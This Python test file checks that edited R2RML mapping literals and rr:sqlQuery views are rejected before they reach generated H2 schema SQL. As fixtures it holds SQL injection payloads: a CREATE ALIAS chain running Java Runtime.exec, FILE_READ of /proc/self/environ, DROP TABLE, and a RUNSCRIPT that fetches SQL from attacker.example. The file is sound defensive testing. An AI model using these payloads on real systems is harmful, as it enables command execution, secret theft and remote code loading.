# Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
# SPDX-License-Identifier: Apache-2.0

"""An ``rr:tableName`` literal must never reach generated SQL verbatim.

``_tables_to_h2_ddl`` interpolates logical table names into the ``schema.sql``
the VKG container feeds to H2's RunScript at startup, and H2's ``CREATE ALIAS``
compiles and runs Java. So a mapping literal that the SQL parser reads as more
than one identifier is remote code execution in that container, not a cosmetic
DDL defect. The names come from an editable R2RML artifact, which makes them
attacker-controlled input to that sink.

Both sinks in the generator are covered here: the per-catalog-table statement
(where ``_align_to_mapping`` may prefer the mapping's literal over the
catalog-derived name) and the coverage guard that emits a ``CREATE TABLE`` for a
mapping literal the catalog never produced.

The fix rejects rather than escapes: re-quoting ``orders`` into ``"orders"``
would rename the table (SQL folds only unquoted names to upper case), the
mapping would then name a table the DDL does not declare, and Ontop fails the
WHOLE namespace. So a well-formed name must come out byte-identical.
"""

from __future__ import annotations

import logging
from collections.abc import Iterator
from contextlib import contextmanager
from unittest.mock import MagicMock, patch

import pytest

pytestmark = pytest.mark.unit

_DS = "11111111-1111-1111-1111-111111111111"

# Each payload closes the generated statement and starts another. The first is
# the full chain from the finding: CREATE ALIAS compiles Java, which is OS
# command execution as the H2 admin the entrypoint used to run scripts as.
_PAYLOADS = [
    "x; CREATE ALIAS EXEC_CMD AS $$ String c() throws Exception "
    '{ return new java.util.Scanner(Runtime.getRuntime().exec("id").getInputStream()).next(); } $$; --.orders',
    "customers (id INTEGER); DROP TABLE customers; --",
    "orders; CALL FILE_READ('/proc/self/environ', NULL); --",
    "orders\"; RUNSCRIPT FROM 'http://attacker.example/evil.sql'; --",
    "orders\nCREATE ALIAS a AS $$ x $$;",
    "orders -- comment out the rest of the file",
]


def _catalog_table(name: str, *, schema: str = "db") -> object:
    from coa_ontology.inducer.services.data_catalog import CatalogTable

    return CatalogTable(
        id=f"{_DS}:{name}",
        name=name,
        fullyQualifiedName=f"{schema}.{name}",
        datasourceId=_DS,
        sourceSchema=schema,
        columns=[{"name": "id", "dataType": "INT"}],
    )


def _mapping(*literals: str) -> str:
    """R2RML naming ``literals`` as logical tables, as an edited artifact would."""
    body = "".join(f'<#tm{i}> rr:logicalTable [ rr:tableName """{lit}""" ] .\n' for i, lit in enumerate(literals))
    return "@prefix rr: <http://www.w3.org/ns/r2rml#> .\n" + body


def _table_names(ttl: str) -> list[str]:
    from coa_ontology.proposals import _mapping_table_names

    return _mapping_table_names(ttl) or []


@pytest.mark.parametrize("payload", _PAYLOADS)
def test_payload_in_the_per_table_sink_is_rejected(payload: str) -> None:
    """A literal matching a catalog table by bare name reaches the first sink."""
    from coa_ontology.proposals import SchemaSqlGenerationError, _tables_to_h2_ddl

    # _align_to_mapping prefers the mapping literal for this table, so the
    # payload is what would be interpolated into its CREATE TABLE.
    with pytest.raises(SchemaSqlGenerationError, match="not valid SQL identifier paths"):
        _tables_to_h2_ddl([_catalog_table("orders")], _table_names(_mapping(payload)))


@pytest.mark.parametrize("payload", _PAYLOADS)
def test_payload_in_the_coverage_guard_sink_is_rejected(payload: str) -> None:
    """A literal with no catalog table of its own reaches the second sink."""
    from coa_ontology.proposals import SchemaSqlGenerationError, _tables_to_h2_ddl

    with pytest.raises(SchemaSqlGenerationError, match="not valid SQL identifier paths"):
        _tables_to_h2_ddl([_catalog_table("orders")], _table_names(_mapping('"orders"', payload)))


def test_the_rejection_names_the_offending_literal() -> None:
    """An operator has to be able to find the mapping line to fix."""
    from coa_ontology.proposals import SchemaSqlGenerationError, _tables_to_h2_ddl

    with pytest.raises(SchemaSqlGenerationError) as exc:
        _tables_to_h2_ddl([_catalog_table("orders")], _table_names(_mapping("bad; DROP TABLE t; --")))

    assert "bad; DROP TABLE t; --" in str(exc.value)


def test_no_sql_is_emitted_before_the_rejection() -> None:
    """The gate runs before any DDL text exists, so there is no partial file."""
    from coa_ontology.proposals import SchemaSqlGenerationError, _tables_to_h2_ddl

    with pytest.raises(SchemaSqlGenerationError) as exc:
        _tables_to_h2_ddl([_catalog_table("orders")], _table_names(_mapping("x; CREATE ALIAS a AS $$ y $$; --")))

    assert "CREATE ALIAS" not in str(exc.value).replace("x; CREATE ALIAS a AS $$ y $$; --", "")


class TestWellFormedNamesAreUnchanged:
    """The other half of the contract: no accepted namespace changes shape."""

    def test_bare_table_name_stays_bare(self) -> None:
        from coa_ontology.proposals import _tables_to_h2_ddl

        ddl = _tables_to_h2_ddl([_catalog_table("orders")], _table_names(_mapping('"orders"')))

        assert 'CREATE TABLE IF NOT EXISTS "orders" ("id" INTEGER);' in ddl
        assert "CREATE SCHEMA" not in ddl

    def test_qualified_names_declare_their_schemas(self) -> None:
        from coa_ontology.proposals import _tables_to_h2_ddl

        tables = [_catalog_table("customers", schema="public"), _catalog_table("customers", schema="sales")]
        # Distinct ids: same bare name in two schemas is what forces qualification.
        tables[1].id = f"{_DS}-b:customers"  # type: ignore[attr-defined]
        tables[1].datasourceId = f"{_DS}-b"  # type: ignore[attr-defined]

        ddl = _tables_to_h2_ddl(tables, _table_names(_mapping('"public"."customers"', '"sales"."customers"')))

        assert 'CREATE SCHEMA IF NOT EXISTS "public";' in ddl
        assert 'CREATE SCHEMA IF NOT EXISTS "sales";' in ddl
        assert 'CREATE TABLE IF NOT EXISTS "public"."customers" ("id" INTEGER);' in ddl
        assert 'CREATE TABLE IF NOT EXISTS "sales"."customers" ("id" INTEGER);' in ddl

    def test_coverage_guard_still_covers_an_undeclared_literal(self) -> None:
        from coa_ontology.proposals import _tables_to_h2_ddl

        ddl = _tables_to_h2_ddl([_catalog_table("orders")], _table_names(_mapping('"orders"', '"legacy"."orders"')))

        assert 'CREATE SCHEMA IF NOT EXISTS "legacy";' in ddl
        assert 'CREATE TABLE IF NOT EXISTS "legacy"."orders" ("id" INTEGER);' in ddl

    def test_a_dot_inside_one_identifier_is_not_a_qualifier(self) -> None:
        """``"q1.results"`` is one table, not schema ``q1`` plus table ``results``."""
        from coa_ontology.proposals import _tables_to_h2_ddl

        ddl = _tables_to_h2_ddl([_catalog_table("q1.results")], _table_names(_mapping('"q1.results"')))

        assert 'CREATE TABLE IF NOT EXISTS "q1.results" ("id" INTEGER);' in ddl
        assert "CREATE SCHEMA" not in ddl


class TestUpdateProposalRejectsAtTheEdit:
    """Screen at write time too, so a bad literal is never stored.

    Without this, the mapping parses as Turtle, saves cleanly, and only blows up
    later inside ``accept`` — where the operator sees a schema-generation failure
    on a proposal they cannot edit any more.
    """

    _PAYLOAD = 'bad; CREATE ALIAS EXEC_CMD AS $$ String c() { return "x"; } $$; --'

    @staticmethod
    def _request(**kwargs: object) -> object:
        from coa_ontology.proposals import UpdateProposalRequest

        return UpdateProposalRequest(proposal_id="p-1", **kwargs)  # type: ignore[arg-type]

    @pytest.fixture(autouse=True)
    def _pending_proposal(self, monkeypatch: pytest.MonkeyPatch) -> None:
        from coa_ontology import dynamo_store

        monkeypatch.setattr(dynamo_store, "get_proposal_by_id", lambda *a, **k: {"status": "pending"})

    def test_inline_r2rml_with_a_payload_is_a_422(self) -> None:
        from coa_ontology.proposals import update_proposal
        from fastapi import HTTPException

        with pytest.raises(HTTPException) as exc:
            update_proposal(self._request(r2rml_turtle=_mapping(self._PAYLOAD)))  # type: ignore[arg-type]

        assert exc.value.status_code == 422
        assert "rr:tableName must be a SQL identifier path" in str(exc.value.detail)
        assert self._PAYLOAD in str(exc.value.detail)

    def test_uploaded_r2rml_with_a_payload_is_a_422(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """The presigned-upload path bypasses the request body, not the check."""
        from coa_ontology import dynamo_store
        from coa_ontology.proposals import update_proposal
        from fastapi import HTTPException

        monkeypatch.setattr(dynamo_store, "_get_artifact_s3", lambda *a, **k: _mapping(self._PAYLOAD))

        request = self._request(r2rml_uploaded=True, upload_revision_id="3f3b0f8a-0000-4000-8000-000000000000")
        with pytest.raises(HTTPException) as exc:
            update_proposal(request)  # type: ignore[arg-type]

        assert exc.value.status_code == 422
        assert "rr:tableName must be a SQL identifier path" in str(exc.value.detail)

    def test_nothing_is_written_when_the_literal_is_rejected(self, monkeypatch: pytest.MonkeyPatch) -> None:
        from coa_ontology import dynamo_store
        from coa_ontology.proposals import update_proposal
        from fastapi import HTTPException

        def _fail(*args: object, **kwargs: object) -> None:
            raise AssertionError("a rejected R2RML artifact must not be persisted")

        monkeypatch.setattr(dynamo_store, "_put_artifact_s3", _fail)
        monkeypatch.setattr(dynamo_store, "update_proposal", _fail)

        with pytest.raises(HTTPException):
            update_proposal(self._request(r2rml_turtle=_mapping(self._PAYLOAD)))  # type: ignore[arg-type]

    @pytest.mark.parametrize("uploaded", [False, True], ids=["inline", "uploaded"])
    def test_a_proposal_open_in_the_designer_takes_no_r2rml(
        self, monkeypatch: pytest.MonkeyPatch, uploaded: bool
    ) -> None:
        """The Ontology designer owns an open draft: this route answers 409 and reads or stores no artifact."""
        from coa_ontology import dynamo_store
        from coa_ontology.proposals import update_proposal
        from fastapi import HTTPException

        def _fail(*args: object, **kwargs: object) -> None:
            raise AssertionError("an edit of a proposal open in the designer must not read or store an artifact")

        open_in_designer = {"status": "pending", "studio": {"revision": 3, "ontology_id": "http://ex.org/o"}}
        monkeypatch.setattr(dynamo_store, "get_proposal_by_id", lambda *a, **k: open_in_designer)
        for name in ("_get_artifact_s3", "_put_artifact_s3", "update_proposal"):
            monkeypatch.setattr(dynamo_store, name, _fail)
        if uploaded:
            request = self._request(r2rml_uploaded=True, upload_revision_id="3f3b0f8a-0000-4000-8000-000000000000")
        else:
            request = self._request(r2rml_turtle=_mapping(self._PAYLOAD))

        with pytest.raises(HTTPException) as exc:
            update_proposal(request)  # type: ignore[arg-type]

        assert exc.value.status_code == 409
        assert exc.value.detail["code"] == "StudioDraftOpen"  # type: ignore[index]

    def test_well_formed_r2rml_still_saves(self, monkeypatch: pytest.MonkeyPatch) -> None:
        from coa_ontology import dynamo_store
        from coa_ontology.proposals import update_proposal

        monkeypatch.setattr(dynamo_store, "_put_artifact_s3", lambda *a, **k: "ns/p-1/r2rml.ttl")
        monkeypatch.setattr(dynamo_store, "update_proposal", lambda *a, **k: None)

        result = update_proposal(self._request(r2rml_turtle=_mapping('"public"."customers"', "orders")))  # type: ignore[arg-type]

        assert result == {"proposal_id": "p-1", "status": "updated"}


class TestUnemittableTableNames:
    """The screening predicate the route and the generator share."""

    def test_reports_only_the_bad_literals_sorted(self) -> None:
        from coa_ontology.proposals import unemittable_table_names

        assert unemittable_table_names(['"orders"', "b; --", "a; --", "db.orders"]) == ["a; --", "b; --"]

    def test_accepts_every_well_formed_shape(self) -> None:
        from coa_ontology.proposals import unemittable_table_names

        well_formed = ['"orders"', '"public"."customers"', "orders", "db.orders", '"q1.results"']

        assert unemittable_table_names(well_formed) == []


def _sqlquery_mapping(query: str) -> str:
    """R2RML whose logical table is an ``rr:sqlQuery`` view (no ``rr:tableName``)."""
    return '@prefix rr: <http://www.w3.org/ns/r2rml#> .\n<#tm> rr:logicalTable [ rr:sqlQuery """' + query + '""" ] .\n'


class TestSqlQueryViewIsRejected:
    """An ``rr:sqlQuery`` logical table carries raw SQL Ontop runs against H2 as
    the admin (``sa``) user — ``FILE_READ``/``CSVWRITE``/``RUNSCRIPT``/``CREATE
    ALIAS`` are all reachable. Induction never emits one, so the ingestion
    boundary refuses it outright.
    """

    # Admin-only H2 call. The tableName gate never looks at rr:sqlQuery, so this
    # mapping passes it entirely — the hole the sqlQuery gate closes.
    _ADMIN_QUERY = "SELECT FILE_READ('/etc/hostname') AS leaked"

    def test_predicate_flags_a_sqlquery_view(self) -> None:
        from coa_ontology.proposals import _r2rml_declares_sql_view

        assert _r2rml_declares_sql_view(_sqlquery_mapping(self._ADMIN_QUERY)) is True

    def test_predicate_ignores_a_plain_tablename_mapping(self) -> None:
        from coa_ontology.proposals import _r2rml_declares_sql_view

        assert _r2rml_declares_sql_view(_mapping("orders", '"public"."customers"')) is False

    def test_predicate_refuses_unparseable_r2rml(self) -> None:
        from coa_ontology.proposals import _r2rml_declares_sql_view

        # Cannot read the SQL -> cannot clear it.
        assert _r2rml_declares_sql_view("this is not turtle @@@") is True

    def test_predicate_is_false_for_empty_mapping(self) -> None:
        from coa_ontology.proposals import _r2rml_declares_sql_view

        assert _r2rml_declares_sql_view(None) is False
        assert _r2rml_declares_sql_view("") is False


class TestUpdateProposalRejectsSqlQueryViews:
    """The write boundary (edit + presigned upload) refuses an rr:sqlQuery view
    with a 422, and stores nothing. Mirrors ``TestUpdateProposalRejectsAtTheEdit``.
    """

    _ADMIN_QUERY = "SELECT FILE_READ('/etc/hostname') AS leaked"

    @staticmethod
    def _request(**kwargs: object) -> object:
        from coa_ontology.proposals import UpdateProposalRequest

        return UpdateProposalRequest(proposal_id="p-1", **kwargs)  # type: ignore[arg-type]

    @pytest.fixture(autouse=True)
    def _pending_proposal(self, monkeypatch: pytest.MonkeyPatch) -> None:
        from coa_ontology import dynamo_store

        monkeypatch.setattr(dynamo_store, "get_proposal_by_id", lambda *a, **k: {"status": "pending"})

    def test_inline_sqlquery_view_is_a_422(self) -> None:
        from coa_ontology.proposals import update_proposal
        from fastapi import HTTPException

        with pytest.raises(HTTPException) as exc:
            update_proposal(self._request(r2rml_turtle=_sqlquery_mapping(self._ADMIN_QUERY)))  # type: ignore[arg-type]

        assert exc.value.status_code == 422
        assert "rr:sqlQuery" in str(exc.value.detail)

    def test_uploaded_sqlquery_view_is_a_422(self, monkeypatch: pytest.MonkeyPatch) -> None:
        from coa_ontology import dynamo_store
        from coa_ontology.proposals import update_proposal
        from fastapi import HTTPException

        monkeypatch.setattr(dynamo_store, "_get_artifact_s3", lambda *a, **k: _sqlquery_mapping(self._ADMIN_QUERY))

        request = self._request(r2rml_uploaded=True, upload_revision_id="3f3b0f8a-0000-4000-8000-000000000000")
        with pytest.raises(HTTPException) as exc:
            update_proposal(request)  # type: ignore[arg-type]

        assert exc.value.status_code == 422
        assert "rr:sqlQuery" in str(exc.value.detail)

    def test_nothing_is_written_when_the_view_is_rejected(self, monkeypatch: pytest.MonkeyPatch) -> None:
        from coa_ontology import dynamo_store
        from coa_ontology.proposals import update_proposal
        from fastapi import HTTPException

        def _fail(*args: object, **kwargs: object) -> None:
            raise AssertionError("a rejected R2RML view must not be persisted")

        monkeypatch.setattr(dynamo_store, "_put_artifact_s3", _fail)
        monkeypatch.setattr(dynamo_store, "update_proposal", _fail)

        with pytest.raises(HTTPException):
            update_proposal(self._request(r2rml_turtle=_sqlquery_mapping(self._ADMIN_QUERY)))  # type: ignore[arg-type]

    def test_plain_tablename_mapping_still_saves(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """The sqlQuery gate must not reject a legitimate rr:tableName mapping."""
        from coa_ontology import dynamo_store
        from coa_ontology.proposals import update_proposal

        monkeypatch.setattr(dynamo_store, "_put_artifact_s3", lambda *a, **k: "ns/p-1/r2rml.ttl")
        monkeypatch.setattr(dynamo_store, "update_proposal", lambda *a, **k: None)

        result = update_proposal(self._request(r2rml_turtle=_mapping('"public"."customers"', "orders")))  # type: ignore[arg-type]

        assert result == {"proposal_id": "p-1", "status": "updated"}


# Stored views and table names on the versioned accept path.
#
# Accept publishes an immutable version (``coa_ontology.versions.publish``), and a
# deploy copies that version's files, ``mappings.r2rml`` among them, to the
# ``latest/`` prefix the VKG container loads (``coa_ontology.versions.deploy``).

_NS = "ns-1"
_ONTO = "http://ex.org/o"
_EX = "http://ex.org/o#"
_ADMIN_QUERY = "SELECT FILE_READ('/etc/hostname') AS leaked"
_BAD_NAME = "orders; CALL FILE_READ('/proc/self/environ', NULL); --"
_ONTOLOGY = f"""@prefix owl: <http://www.w3.org/2002/07/owl#> .
<{_ONTO}> a owl:Ontology .
<{_EX}Customer> a owl:Class .
<{_EX}Order> a owl:Class .
<{_EX}Row> a owl:Class .
"""
_SCHEMA_SQL = 'CREATE TABLE IF NOT EXISTS "public"."customers" ("id" INTEGER);'


def _tmap(name: str, logical_table: str, extra: str = "") -> str:
    """The TriplesMap ``{name}Map`` of class ``name``, whose logical table is ``[ logical_table ]``."""
    return (
        f"<{_EX}{name}Map> a rr:TriplesMap ;\n"
        f"    rr:logicalTable [ {logical_table} ] ;\n"
        f'    rr:subjectMap [ rr:template "{_EX}{name}/{{id}}" ; rr:class <{_EX}{name}> ]{extra} .\n'
    )


def _r2rml(*maps: str) -> str:
    return "@prefix rr: <http://www.w3.org/ns/r2rml#> .\n" + "".join(maps)


_CUSTOMERS = _tmap("Customer", r'rr:tableName "\"public\".\"customers\""')
_ORDERS = _tmap("Order", 'rr:tableName "orders"')
# The two hand-edited maps a pre-fix mapping can hold, both of class Row.
_VIEW = _tmap("Row", f'rr:sqlQuery """{_ADMIN_QUERY}"""')
_BAD = _tmap("Row", f'rr:tableName "{_BAD_NAME}"')
# The view's map as a proposal redefines it: induced from a table, under the same map IRI.
_ROWS = _tmap("Row", 'rr:tableName "rows"')
# The customers map with a join into the view's map.
_CUSTOMERS_JOINING_THE_VIEW = _tmap(
    "Customer",
    r'rr:tableName "\"public\".\"customers\""',
    f" ;\n    rr:predicateObjectMap [ rr:predicate <{_EX}row> ; rr:objectMap [ rr:parentTriplesMap <{_EX}RowMap> ] ]",
)


def _publish_request(r2rml: str, proposal: str = "p-1", **kw: object) -> object:
    from coa_ontology.versions import publish

    return publish.PublishRequest(
        namespace=_NS,
        ontology_id=_ONTO,
        ontology_turtle=_ONTOLOGY,
        r2rml_turtle=r2rml,
        source_proposal_id=proposal,
        created_by="alice",
        datasource_ids=["ds-1"],
        **kw,  # type: ignore[arg-type]
    )


@contextmanager
def _published_before_the_fix() -> Iterator[None]:
    """Publish as an accept did before publishing refused views and non-identifier table names."""
    from coa_ontology.versions import publish

    with (
        patch.object(publish, "_refuse_unsafe_mapping"),
        patch.object(publish, "_drop_inherited_views"),
        patch.object(publish, "_drop_inherited_table_names"),
    ):
        yield


def _version_mapping(version: int) -> str:
    from coa_ontology.versions import storage

    return storage.require_version_file(_NS, version, "mappings.r2rml")


def _s3_keys(aws: object, prefix: str) -> list[str]:
    listed = aws.s3.list_objects_v2(Bucket=aws.bucket, Prefix=prefix)  # type: ignore[attr-defined]
    return [obj["Key"] for obj in listed.get("Contents", [])]


class TestStoredSqlQueryViewNeverPublishes:
    """A proposal stored before the edit boundary refused views can still hold an
    ``rr:sqlQuery``, and so can a version published, or a ``latest/`` mapping
    written, before then. Accepting such a proposal must be refused, and a stored
    view must never reach a new version's ``mappings.r2rml`` or
    ``latest/mappings.r2rml`` (the mapping the VKG container loads), which a deploy
    copies from the version.
    """

    @pytest.fixture
    def schema_sql(self) -> Iterator[MagicMock]:
        with patch("coa_ontology.proposals._generate_schema_sql", return_value=_SCHEMA_SQL) as generate:
            yield generate

    def test_a_publish_drops_an_inherited_view_but_keeps_the_rest(
        self, versions_aws: object, schema_sql: MagicMock, caplog: pytest.LogCaptureFixture
    ) -> None:
        from coa_ontology.versions import publish, storage

        with _published_before_the_fix():
            assert publish.publish_version(_publish_request(_r2rml(_CUSTOMERS, _VIEW))) == 1  # type: ignore[arg-type]
        assert "FILE_READ" in _version_mapping(1)  # what an accept before the fix left behind

        with caplog.at_level(logging.ERROR, logger="versions.publish"):
            assert publish.publish_version(_publish_request(_r2rml(_ORDERS), "p-2")) == 2  # type: ignore[arg-type]
        storage.publish_to_latest(_NS, 2)  # the deploy's ``latest`` step

        for body in (_version_mapping(2), storage.read_latest(_NS, "mappings.r2rml") or ""):
            assert set(_table_names(body)) == {'"public"."customers"', "orders"}
            assert "sqlQuery" not in body and "FILE_READ" not in body
        assert f"{_EX}RowMap" in caplog.text

    def test_a_proposal_that_redefines_the_view_map_as_a_table_keeps_the_joins_into_it(
        self, versions_aws: object, schema_sql: MagicMock, caplog: pytest.LogCaptureFixture
    ) -> None:
        from coa_ontology.versions import publish, snapshot

        with _published_before_the_fix():
            publish.publish_version(_publish_request(_r2rml(_CUSTOMERS_JOINING_THE_VIEW, _VIEW)))  # type: ignore[arg-type]

        with caplog.at_level(logging.ERROR, logger="versions.publish"):
            assert publish.publish_version(_publish_request(_r2rml(_ROWS), "p-2")) == 2  # type: ignore[arg-type]

        body = _version_mapping(2)
        assert set(_table_names(body)) == {'"public"."customers"', "rows"}
        assert "sqlQuery" not in body and "FILE_READ" not in body
        joins = set(snapshot.parse_turtle(body).objects(None, snapshot.RR.parentTriplesMap))
        assert {str(j) for j in joins} == {f"{_EX}RowMap"}  # the customers map still joins to it
        assert "dropped" not in caplog.text  # nothing that reads a view was left to drop

    def test_a_publish_writes_no_mapping_when_the_only_inherited_one_is_a_view(
        self, versions_aws: object, schema_sql: MagicMock
    ) -> None:
        from coa_ontology.versions import publish, storage

        with _published_before_the_fix():
            publish.publish_version(_publish_request(_r2rml(_VIEW)))  # type: ignore[arg-type]
        storage.publish_to_latest(_NS, 1)  # deployed before the fix, so latest/ serves the view
        assert "FILE_READ" in (storage.read_latest(_NS, "mappings.r2rml") or "")

        # An unstructured proposal maps nothing, so the next version has no mapping at all.
        assert publish.publish_version(_publish_request("", "p-2")) == 2  # type: ignore[arg-type]
        assert "mappings.r2rml" not in storage.read_manifest(_NS, 2)["files"]  # type: ignore[index]
        storage.publish_to_latest(_NS, 2)

        assert storage.read_latest(_NS, "mappings.r2rml") is None
        assert storage.read_latest(_NS, "ontology.ttl")

    def test_a_first_version_captured_from_latest_leaves_its_view_out(
        self, versions_aws: object, schema_sql: MagicMock
    ) -> None:
        """A namespace that predates versions has its live ontology and ``latest/`` mapping captured as v1."""
        from coa_ontology import dynamo_store
        from coa_ontology.versions import publish

        dynamo_store.put_ontology_registry(_NS, _ONTO, {"uri": _ONTO, "ontology_type": "induced"})
        versions_aws.s3.put_object(  # type: ignore[attr-defined]
            Bucket=versions_aws.bucket,  # type: ignore[attr-defined]
            Key=f"ontologies/{_NS}/latest/mappings.r2rml",
            Body=_r2rml(_CUSTOMERS, _VIEW).encode(),
        )
        with patch("coa_ontology.stores.neptune_db_graph._gsp_get_turtle", return_value=_ONTOLOGY):
            assert publish.publish_version(_publish_request(_r2rml(_ORDERS), "p-2")) == 2  # type: ignore[arg-type]

        assert set(_table_names(_version_mapping(1))) == {'"public"."customers"'}
        assert set(_table_names(_version_mapping(2))) == {'"public"."customers"', "orders"}
        assert all("sqlQuery" not in _version_mapping(v) for v in (1, 2))

    @pytest.mark.parametrize("mode", ["union", "replace"])
    @pytest.mark.parametrize(
        ("mapping", "refusal"),
        [
            (_r2rml(_CUSTOMERS, _VIEW), "not an rr:sqlQuery view"),
            (_r2rml(_CUSTOMERS, _BAD), "rr:tableName must be a SQL identifier path"),
        ],
        ids=["view", "non-identifier-table-name"],
    )
    def test_a_publish_refuses_the_proposals_mapping_before_anything_is_written(
        self, versions_aws: object, schema_sql: MagicMock, mapping: str, refusal: str, mode: str
    ) -> None:
        """In replace mode the mapping is a designer draft's, the whole next version's."""
        from coa_ontology import dynamo_store
        from coa_ontology.versions import publish, registry, snapshot

        # A namespace that predates versions: its first accept would capture the live ontology as v1.
        dynamo_store.put_ontology_registry(_NS, _ONTO, {"uri": _ONTO, "ontology_type": "induced"})
        live = MagicMock(return_value=_ONTOLOGY)
        with (
            patch("coa_ontology.stores.neptune_db_graph._gsp_get_turtle", live),
            pytest.raises(snapshot.SnapshotValidationError, match=refusal),
        ):
            publish.publish_version(_publish_request(mapping, mode=mode))  # type: ignore[arg-type]

        assert registry.list_versions(_NS) == []  # no version reserved, the bootstrap's v1 included
        live.assert_not_called()
        schema_sql.assert_not_called()
        assert _s3_keys(versions_aws, f"ontologies/{_NS}/versions/") == []

    def test_the_designer_base_drops_an_inherited_view_and_refuses_the_proposals_own(
        self, versions_aws: object, schema_sql: MagicMock
    ) -> None:
        """Opening a draft and rebasing one both build its base with ``union_candidate``."""
        from coa_ontology.versions import publish, snapshot

        with _published_before_the_fix():
            publish.publish_version(_publish_request(_r2rml(_CUSTOMERS_JOINING_THE_VIEW, _VIEW)))  # type: ignore[arg-type]

        _, r2rml = publish.union_candidate(_publish_request(_r2rml(_ORDERS), "p-2"), 1)  # type: ignore[arg-type]
        assert (None, snapshot.RR.sqlQuery, None) not in r2rml
        assert {str(t) for t in r2rml.objects(None, snapshot.RR.tableName)} == {'"public"."customers"', "orders"}
        assert not set(r2rml.objects(None, snapshot.RR.parentTriplesMap))  # the join into the view went too

        with pytest.raises(snapshot.SnapshotValidationError, match="rr:sqlQuery"):
            publish.union_candidate(_publish_request(_r2rml(_VIEW), "p-3"), 1)  # type: ignore[arg-type]

    @pytest.mark.parametrize(
        ("mapping", "refusal"),
        [
            (_r2rml(_CUSTOMERS, _VIEW), "not an rr:sqlQuery view"),
            (_r2rml(_CUSTOMERS, _BAD), "rr:tableName must be a SQL identifier path"),
        ],
        ids=["view", "non-identifier-table-name"],
    )
    def test_opening_a_draft_refuses_the_proposals_mapping_before_capturing_v1(
        self, versions_aws: object, schema_sql: MagicMock, mapping: str, refusal: str
    ) -> None:
        """``merged_base`` (opening and rebasing a draft) checks the mapping before the bootstrap, as a publish does."""
        from coa_ontology import dynamo_store
        from coa_ontology.studio import draft
        from coa_ontology.versions import registry

        dynamo_store.put_ontology_registry(_NS, _ONTO, {"uri": _ONTO, "ontology_type": "induced"})
        item = {"job_id": "j-1", "ontology_turtle": _ONTOLOGY, "r2rml_turtle": mapping, "metadata": {"label": "Rows"}}
        live = MagicMock(return_value=_ONTOLOGY)
        with (
            patch("coa_ontology.stores.neptune_db_graph._gsp_get_turtle", live),
            pytest.raises(draft.StudioError, match=refusal) as exc,
        ):
            draft.merged_base(_NS, "p-1", item, ontology_id=_ONTO, created_by="alice")

        assert "cannot be merged onto no version" in str(exc.value)
        assert registry.list_versions(_NS) == []  # the bootstrap's v1 was not captured
        live.assert_not_called()

    @staticmethod
    def _accept(monkeypatch: pytest.MonkeyPatch, item_r2rml: str, reviewed: dict[str, str] | None) -> object:
        from coa_ontology import dynamo_store, proposals
        from coa_ontology.versions import publish
        from fastapi import HTTPException

        def _fail(*args: object, **kwargs: object) -> None:
            raise AssertionError("a refused accept must not change the proposal, publish, or start the worker")

        monkeypatch.setattr(
            dynamo_store,
            "get_proposal_by_id",
            lambda *a, **k: {
                "status": "pending",
                "job_id": "j-1",
                "ontology_id": "http://ex.org/o#",
                "ontology_turtle": "<http://ex.org/C> a <http://www.w3.org/2002/07/owl#Class> .",
                "r2rml_turtle": item_r2rml,
            },
        )
        monkeypatch.setattr(dynamo_store, "get_reviewed_proposal", lambda *a, **k: reviewed)
        monkeypatch.setattr(dynamo_store, "update_proposal", _fail)
        monkeypatch.setattr(proposals, "Thread", _fail)
        monkeypatch.setattr(publish, "publish_version", _fail)

        with pytest.raises(HTTPException) as exc:
            proposals.accept_proposal("p-1", namespace="ns")
        return exc.value

    def test_accept_of_a_stored_view_is_a_422_and_starts_nothing(self, monkeypatch: pytest.MonkeyPatch) -> None:
        refused = self._accept(monkeypatch, _sqlquery_mapping(_ADMIN_QUERY), None)

        assert refused.status_code == 422  # type: ignore[attr-defined]
        assert "rr:sqlQuery" in str(refused.detail)  # type: ignore[attr-defined]

    def test_accept_refuses_a_view_in_the_reviewed_copy_it_would_publish(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """The accept publishes the steward-reviewed copy when there is one (``proposal_turtle``)."""
        reviewed = {"r2rml_turtle": _sqlquery_mapping(_ADMIN_QUERY)}
        refused = self._accept(monkeypatch, _mapping('"public"."customers"'), reviewed)

        assert refused.status_code == 422  # type: ignore[attr-defined]
        assert "rr:sqlQuery" in str(refused.detail)  # type: ignore[attr-defined]


# What the generator before the identifier check wrote for ``_BAD``: the literal spliced in as written.
_SPLICED_SCHEMA_SQL = f'CREATE TABLE IF NOT EXISTS {_BAD_NAME} ("id" INTEGER);'


class TestInheritedTableNameIsDropped:
    """A version published before the edit boundary existed can hold an
    ``rr:tableName`` that is not a SQL identifier path, which ``vkg/schema.sql``
    cannot declare and a deployment refuses. The next publish drops its map, as it
    drops a view, so the version it publishes can be deployed; it never emits the
    literal. A first version captured from ``latest/`` keeps the map, because it
    keeps the ``schema.sql`` that was generated from it.
    """

    @pytest.fixture
    def schema_sql(self) -> Iterator[MagicMock]:
        with patch("coa_ontology.proposals._generate_schema_sql", return_value=_SCHEMA_SQL) as generate:
            yield generate

    def test_the_next_publish_drops_the_map_and_its_version_can_be_deployed(
        self, versions_aws: object, caplog: pytest.LogCaptureFixture
    ) -> None:
        from coa_ontology.versions import deploy, publish, snapshot, storage

        # The customers map joins the Row map, whose table name is not an identifier path.
        with (
            _published_before_the_fix(),
            patch("coa_ontology.proposals._generate_schema_sql", return_value=_SPLICED_SCHEMA_SQL),
        ):
            publish.publish_version(_publish_request(_r2rml(_CUSTOMERS_JOINING_THE_VIEW, _BAD)))  # type: ignore[arg-type]

        with (
            patch("coa_ontology.proposals._generate_schema_sql", return_value=_SCHEMA_SQL) as generate,
            caplog.at_level(logging.ERROR, logger="versions.publish"),
        ):
            assert publish.publish_version(_publish_request(_r2rml(_ORDERS), "p-2")) == 2  # type: ignore[arg-type]

        body = _version_mapping(2)
        assert set(_table_names(body)) == {'"public"."customers"', "orders"}
        assert not set(snapshot.parse_turtle(body).objects(None, snapshot.RR.parentTriplesMap))  # the join went too
        # v2's schema.sql is generated from v2's mapping; nothing of v1's is carried over.
        assert "FILE_READ" not in generate.call_args.args[2]
        assert storage.read_version_file(_NS, 2, "vkg/schema.sql") == _SCHEMA_SQL
        # The log names the map, not the literal.
        assert f"{_EX}RowMap" in caplog.text and "FILE_READ" not in caplog.text
        assert deploy._load_target(_NS, 2).mapping_refusal is None
        assert deploy._load_target(_NS, 1).mapping_refusal is not None  # v1 itself is still refused

